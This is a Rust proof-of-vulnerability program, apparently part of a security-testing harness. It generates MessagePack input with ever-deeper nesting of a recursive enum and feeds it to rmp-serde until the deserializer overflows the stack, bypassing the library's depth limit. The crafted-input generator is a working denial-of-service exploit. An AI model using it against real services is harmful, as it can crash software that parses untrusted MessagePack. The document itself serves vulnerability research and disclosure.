// PoV: rmp-serde / enum — recursive enum E{A(Box<E>),B} nested via fixmap-of-one {"A":...}; deserialize_enum never touches the 1024-deep depth budget
// Amplifier: recursive enum E{A(Box<E>),B} nested via fixmap-of-one {"A":...}; deserialize_enum never touches the 1024-deep depth budget
// Expected terminal signal: stack overflow (StackOverflow analog).
//
//   cargo run --release --bin pov-01-enum        # escalate

fn generate(n: u64) -> Vec<u8> {
    let n = n as usize;
    let mut v = Vec::with_capacity(3 * n + 2);
    for _ in 0..n {
        v.extend_from_slice(&[0x81, 0xA1, 0x41]);
    }
    v.extend_from_slice(&[0xA1, 0x42]);
    v
}

fn consume(data: &[u8]) -> Result<(), String> {
    #[derive(serde::Deserialize)]
    enum E {
        A(Box<E>),
        #[allow(dead_code)]
        B,
    }
    match rmp_serde::from_slice::<E>(data) {
        Ok(_v) => Ok(()),
        Err(e) => Err(e.to_string()),
    }
}

// --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) ---
use std::io::Write;
use std::time::Instant;

fn bounded(msg: &str) -> String {
    let lines: Vec<&str> = msg.lines().take(40).collect();
    lines.join("\n")
}

fn escalate<G, C>(generate: G, consume: C)
where
    G: Fn(u64) -> Vec<u8>,
    C: Fn(&[u8]) -> Result<(), String>,
{
    // 60s watchdog: a background thread prints the terminal lines and exits.
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(60));
        println!("timeout reached");
        let _ = std::io::stdout().flush();
        std::process::exit(3);
    });
    let mut level: u64 = 1;
    loop {
        println!("input at level {} started", level);
        let _ = std::io::stdout().flush();
        let t0 = Instant::now();
        let data = generate(level);
        let gen_us = t0.elapsed().as_micros();
        let t1 = Instant::now();
        // A recoverable Err is a benign per-level domain error (a guard): report and continue.
        // A stack overflow / allocation failure aborts the process uncaught (the real finding).
        match consume(&data) {
            Ok(()) => {
                let load_us = t1.elapsed().as_micros();
                println!(
                    "input at level {} is {} bytes, generated in {}ms and consumed in {}ms",
                    level, data.len(), gen_us, load_us
                );
            }
            Err(e) => {
                println!("--- other exception stacktrace started here --- ");
                println!("at input level {} (consumption)", level);
                println!("{}", bounded(&e));
                println!("--- other exception stacktrace ends here --- ");
            }
        }
        let _ = std::io::stdout().flush();
        level = level.saturating_mul(2);
    }
}

fn main() {
    escalate(generate, consume);
}
